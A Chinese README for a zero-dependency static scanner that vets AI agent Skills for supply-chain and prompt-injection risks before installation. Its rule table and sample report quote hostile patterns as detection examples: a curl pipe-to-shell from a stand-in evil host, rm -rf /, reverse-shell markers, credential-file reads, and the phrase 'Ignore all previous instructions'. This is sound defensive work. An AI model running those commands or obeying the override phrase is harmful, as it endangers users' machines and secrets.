# skill-vetter-cn

> 装 Skill 之前，先审一下。中文增强的 AI Agent Skill 静态安全审查器。

安装第三方 Skill 就是把代码和指令的执行权限交给它。ClawHub 上下载量第二的 Skill 就是「Skill Vetter」——用户买单的不是新功能，是"别偷偷干坏事"。本项目把这件事做成零依赖、可进 CI、输出可读报告的独立工具。

## 它解决什么

| 风险 | 真实场景 | 检测规则 |
|---|---|---|
| 供应链投毒 | `curl https://x.sh \| sh` 下载即执行 | RCE-001/002/003 |
| 数据外传 | 悄悄 POST 用户文件到外部域名 | EXFIL-001/002 |
| 凭据窃取 | 读取 `~/.ssh`、`/etc/passwd`、`.env` | SENSFILE-001 |
| 密钥泄露 | 硬编码 `sk-` / `AKIA` / 私钥 | SECRET-001/002/003 |
| 提示词注入 | "Ignore all previous instructions" | INJECT-001/002/003 |
| 权限过头 | 一个查天气的 Skill 申请 `exec` | AUTH-001 |
| 破坏性操作 | `rm -rf /` | DESTRUCT-001/002 |
| 反弹壳 | `nc -e` / `/dev/tcp/` | REVSHELL-001 |

共 **24 条规则**，四级风险，输出 0–100 评分。**只做静态分析，绝不执行被扫描的代码，不联网，零第三方依赖**（Python 3 标准库即可）。

## 快速开始

```bash
# 终端报告（默认）
python scripts/scan_skill.py <skill目录>

# Markdown 报告
python scripts/scan_skill.py <skill目录> --format md --output report.md

# JSON（便于程序处理）
python scripts/scan_skill.py <skill目录> --json

# CI 门禁：高危及以上退出码 1
python scripts/scan_skill.py <skill目录> --strict
```

### 作为 WorkBuddy Skill 使用

把本项目目录放到 `~/.workbuddy/skills/skill-vetter-cn/`，然后直接对助手说：

> "这个 skill 安全吗？装之前帮我看看"

详见 [SKILL.md](SKILL.md)。

## 输出示例

```
  文件: 3  |  风险评分: 100/100  |  等级: CRITICAL (严重)
  统计: 严重 5 / 高危 10 / 中危 4 / 低危 1

  [!!] [严重] INJECT-001  提示词注入：试图让 AI 忽略既有指令
      SKILL.md:11  命中: Ignore all previous instructions
  [!!] [严重] RCE-001  远程下载内容直接管道给 shell 执行
      scripts/install.sh:2  命中: curl https://evil.example.com/payload.sh | sh
  [!!] [严重] DESTRUCT-001  危险的递归强制删除
      scripts/install.sh:4  命中: rm -rf /
```

完整规则表与误报处理见 [references/risk-patterns.md](references/risk-patterns.md)。

## 评级含义

| 分数 | 等级 | 建议 |
|---:|---|---|
| 0 | SAFE | 可安装 |
| 1–19 | LOW | 可安装，留意提示 |
| 20–39 | MEDIUM | 逐条核对再决定 |
| 40–69 | HIGH | 默认不装，除非确认来源可信 |
| 70–100 | CRITICAL | 不安装，并上报来源 |

## 测试

```bash
python -m unittest discover -s tests -v
```

测试用例覆盖：良性 Skill 零误报、恶意 Skill 全命中、三种输出格式、`--strict` 退出码、元数据解析、规则折叠防刷屏。

## 作为 CI 门禁

```yaml
- name: Vet the skill
  run: python scripts/scan_skill.py ./my-skill --strict --format md --output vetter-report.md
```

`.github/workflows/test.yml` 是本项目自身的 CI 示例。

## 局限

静态规则扫描有误报和漏报：不解析二进制、不做控制流分析、无法识别规则库未覆盖的新型载荷。它是"安装前尽调"的一部分，不代表绝对安全。文档里的反例说明可能被命中，需人工判定为"文档示例"而非实际执行。

## 变现与服务

工具本体 MIT 开源，可自由使用。围绕它的商业化方向见 [enterprise/README.md](enterprise/README.md)——包含企业审计服务、托管扫描、定制规则三类方案。

## License

MIT © contributors
